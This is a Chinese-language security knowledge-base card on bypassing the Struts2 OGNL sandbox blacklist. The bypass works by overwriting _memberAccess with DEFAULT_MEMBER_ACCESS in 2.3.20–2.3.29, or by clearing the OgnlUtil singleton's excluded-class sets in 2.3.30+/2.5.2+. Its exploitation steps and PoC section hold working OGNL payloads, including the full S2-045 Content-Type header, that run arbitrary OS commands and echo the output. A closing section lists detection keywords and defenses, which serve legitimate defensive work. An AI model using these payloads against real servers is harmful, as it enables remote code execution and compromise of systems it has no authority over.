---
id: web-java-framework-struts2-ognl-sandbox-excluded-classes-bypass
title: Struts2 OGNL 沙箱黑名单（struts.excludedClasses）与绕过：2.3.20–2.3.29 覆写 _memberAccess 为 DefaultMemberAccess，2.3.30+/2.5.2+ 用 OgnlUtil 单例 clear 清空 Set
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-ognl-sandbox-excluded-classes-bypass
tags:
- java
- struts2
- ognl
- sandbox-bypass
- memberaccess
- expression-injection
- rce
- defense-bypass
cve: []
severity: critical
confidence: high
affected_versions: Struts 2.3.20 - 2.3.29；Struts 2.3.30+ / 2.5.2+（原文节标题）
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1297
  verified_at: '2026-12-15T08:01:34+08:00'
  notes: 已对照原文核对：struts.excludedClasses/excludedPackageNamePatterns 配置、SecurityMemberAccess extends DefaultMemberAccess、DEFAULT_MEMBER_ACCESS 覆盖（2.3.20-2.3.29）、2.3.30+/2.5.2+ 黑名单 diff 与 OgnlUtil 单例 clear 思路、相关 PoC 与 11 张图均一致；affected_versions 按原文节标题；未实测
url: /docs/web/java/framework/struts2/web-java-framework-struts2-ognl-sandbox-excluded-classes-bypass/
draft: false
kb_aliases:
- Struts2 沙箱绕过
- struts.excludedClasses
- struts.excludedPackageNamePatterns
- _memberAccess 覆盖 DEFAULT_MEMBER_ACCESS
- OgnlContext.DEFAULT_MEMBER_ACCESS
- OgnlUtil getExcludedClasses clear
- setMemberAccess
- OgnlUtil 单例
---

## 一句话结论

Struts 2.3.20 起新增 `struts.excludedClasses` / `struts.excludedPackageNamePatterns` 沙箱，由 OGNL 上下文中的 `SecurityMemberAccess` 限制对 Runtime、System、ClassLoader 等类的静态方法调用；但 `#_memberAccess` 本身是上下文里可写的对象：2.3.20–2.3.29 可执行 `#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS`，把它替换为 `SecurityMemberAccess` 父类 `DefaultMemberAccess` 的静态单例（`isAccessible` 只做 `Modifier.isPublic` 判断、不做 excludedClasses 检查），静态方法访问即恢复；2.3.30+/2.5.2+ 把 ProcessBuilder、MemberAccess、DefaultMemberAccess、SecurityMemberAccess 等也加入黑名单，仍可从 DI 容器取 `OgnlUtil` 单例（`#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)`），对内部存放黑名单的 Set 执行 `getExcludedPackageNames().clear()`、`getExcludedClasses().clear()` 清空后，再 `#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)` 即可执行命令 —— S2-045 的 payload 即此思路。

## 原理

- **2.3.20 的沙箱配置**（原文节标题 `struts2-2.3.20-struts2-2.3.29`）：
  ```xml
  <constant name="struts.excludedClasses"
    value="java.lang.Object, java.lang.Runtime, java.lang.System, java.lang.Class,
           java.lang.ClassLoader, java.lang.Shutdown, ognl.OgnlContext, ognl.MemberAccess,
           ognl.ClassResolver, ognl.TypeConverter, com.opensymphony.xwork2.ActionContext" />
  <constant name="struts.excludedPackageNamePatterns"
    value="^java\.lang\..*,^ognl.*,^(?!javax\.servlet\..+)(javax\..+)" />
  ```
  这两个配置用于「严格验证排除一些不安全的对象类型」，过滤 Struts 标签等处的静态方法调用（`java.lang.*`/`ognl.*` 整包被排除）。
- **为什么旧思路失效**：S2-005 一类老 payload 依赖改写上下文中的开关（`#_memberAccess.allowStaticMethodAccess=true` 等）突破静态方法限制；2.3.20 的修复把 Runtime/System/Class 等类从上下文排除，即使打开开关也调用不到这些类（图 08 下断点：`this = SecurityMemberAccess@6647`，`allowStaticMethodAccess=false`，`excludedClasses` HashSet size=11 含 Runtime/ActionContext/System/OgnlContext/TypeConverter/Class/Object/ClassResolver 等）。
- **覆写 _memberAccess**：`OgnlContext` 中定义了 `public static final MemberAccess DEFAULT_MEMBER_ACCESS = new DefaultMemberAccess(false);`。`SecurityMemberAccess` 继承 `DefaultMemberAccess`；安全检查（`isAccessible` 时对 excludedClasses/excludedPackageNames 的判断）只在 `SecurityMemberAccess` 里做，`DefaultMemberAccess.isAccessible`（图 09）只是 `boolean result = Modifier.isPublic(modifiers);`（不满足再按 allowPrivate/Protected/Package 处理）后直接返回。因此执行 `#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS` 把上下文里的 `SecurityMemberAccess` 替换成父类 `DefaultMemberAccess` 实例后，`@java.lang.Runtime@getRuntime()` 这类 public static 方法绕过黑名单（图 09 断点 `this = DefaultMemberAccess@6917`，`isAccessible` 返回 true）。
- **2.3.30+/2.5.2+ 的黑名单加固**（图 11 diff）：`struts.excludedClasses` 新增 `java.lang.ProcessBuilder`、`ognl.MemberAccess`、`ognl.DefaultMemberAccess`、`com.opensymphony.xwork2.ognl.SecurityMemberAccess` 等（上一版 PoC 里的 MemberAccess/DefaultMemberAccess 已进黑名单），直接引用 `DEFAULT_MEMBER_ACCESS` 会被拦。
- **clear 绕过**：S2-045 的 payload 先 `#container=#context['com.opensymphony.xwork2.ActionContext.container']`，再 `#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)` —— DI 容器的 `getInstance()` 是单例模式（只初始化一次，每次调用返回同一个对象，即框架 OGNL 解析实际使用的 OgnlUtil）；黑名单存放在 OgnlUtil 的 `Set` 字段中，可对该单例调用 `getExcludedPackageNames().clear()`、`getExcludedClasses().clear()` 直接清空；最后 `#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)` 恢复成员访问，ProcessBuilder/IOUtils 即可执行并回显命令。

## 触发条件

- 目标存在任意 OGNL 注入入口（S2-033/S2-037/S2-045/S2-057/S2-059 等均可复用本绕过）。
- Struts 版本处于 2.3.20–2.3.29（`_memberAccess` 覆写）或 2.3.30+/2.5.2+（OgnlUtil 单例 clear 黑名单）；早期版本（2.3.20 之前）可用 S2-005 的 allowStaticMethodAccess 思路。
- OGNL 表达式能访问 `#context`/`#container` 并调用其方法（未被额外白名单限制）。
- 请求中引号等字符会被转义时，可用 `#parameters.xxx[0]` 从请求参数读取字符串值。

## 利用步骤

1. 确认 OGNL 注入点并先验证 `@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS` 等是否被黑名单拦截（可先探测 `@java.lang.Runtime@getRuntime()` 是否可调）。
2. **2.3.20–2.3.29**：在 OGNL 表达式开头加入
   `#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS`，随后执行 `@java.lang.Runtime@getRuntime().exec(...)` 等静态方法调用。
3. **2.3.30+/2.5.2+**：按 S2-045 payload 的模式清空单例 OgnlUtil 的 Set：
   ```
   (#nike='multipart/form-data').
   ((#container=#context['com.opensymphony.xwork2.ActionContext.container']).
    (#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).
    (#ognlUtil.getExcludedPackageNames().clear()).
    (#ognlUtil.getExcludedClasses().clear()).
    (#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS))).
   ...
   ```
   之后再 `new java.lang.ProcessBuilder(#cmds).start()`，并用 `@org.apache.commons.io.IOUtils@copy(#process.getInputStream(), #ros)` 把输出写回响应。
4. 参数里的字符串（命令、类名）用 `#parameters.command[0]` 等读取，避免引号被转义造成 OGNL 语法错误。
5. 验证：查看响应中的命令输出（`#wr.print(#rs)` / `IOUtils.copy` 到 response 输出流），或改用 DNS/延时盲注。

## PoC

```text
# 2.3.20 - 2.3.29：覆写 _memberAccess 为 DefaultMemberAccess（原文 S2-033 payload 首段）
#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS,#xx=123,#rs=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec(#parameters.command[0]).getInputStream()),#wr=#context[#parameters.obj[0]].getWriter(),#wr.print(#rs),#wr.close(),#xx.toString

# 2.3.30+ / 2.5.2+：经 container 拿 OgnlUtil 单例并 clear 黑名单 Set，再 setMemberAccess（原文 S2-045 payload 片段）
Content-Type: %{(#nike='multipart/form-data').((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS))).(#cmd='"whoami"').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())};  boundary=---------------------------96954656263154098574003468
```

## 变体与关联

- 早期同类：[[web-java-framework-struts2-s2-005-memberaccess-allowstatic-bypass]]（`#_memberAccess.allowStaticMethodAccess=true` + excludeProperties 清空，2.0.0–2.1.8.1）。
- 后续同类：[[web-java-framework-struts2-s2-057-namespace-alwaysselectfullnamespace-ognl-rce]]（payload 内含 OgnlUtil clear + setMemberAccess）、[[web-java-framework-struts2-s2-059-uibean-id-double-ognl-rce]]（OgnlUtil setExcludedClasses/setExcludedPackageNames 清空）、[[web-java-framework-struts2-s2-061-beanmap-ognl-rce]] / [[web-java-framework-struts2-s2-062-uibean-name-double-ognl-beanmap-sandbox]]（BeanMap 改 SecurityMemberAccess）。
- 同篇文章入口卡：[[web-java-framework-struts2-s2-033-s2-037-rest-dmi-ognl-rce]]、[[web-java-framework-struts2-s2-045-content-type-ognl-rce]]。
- 变体：2.3.30+ 的 OgnlUtil 也可用 `setExcludedClasses('')`/`setExcludedPackageNames('')` 置空（S2-059 写法）；用 `@java.lang.ProcessBuilder@` 或 `freemarker.template.utility.Execute` 替换 Runtime.exec。

## 检测与防御

- 检测：请求中 OGNL 特征 `#_memberAccess`、`DEFAULT_MEMBER_ACCESS`、`getExcludedClasses`、`getExcludedPackageNames`、`setMemberAccess`、`OgnlUtil`、`#container`、`ActionContext.container`、`ProcessBuilder`。
- 检测：请求参数/头出现大量 `(#` 串联表达式、`@ognl.`、`@java.lang.` 等；响应异常包含命令输出。
- 防御：升级到已修复相应 S2 漏洞的 Struts2 版本；不要把可控字符串送进 OGNL 求值入口（rest 路径 method、Content-Type、namespace 等）；关闭 DMI；OGNL 表达式做字符白名单/长度限制；对 OGNL 黑名单绕过类关键字做 WAF/IDS 检测；开启 RASP 对 OGNL 求值调用栈监控。
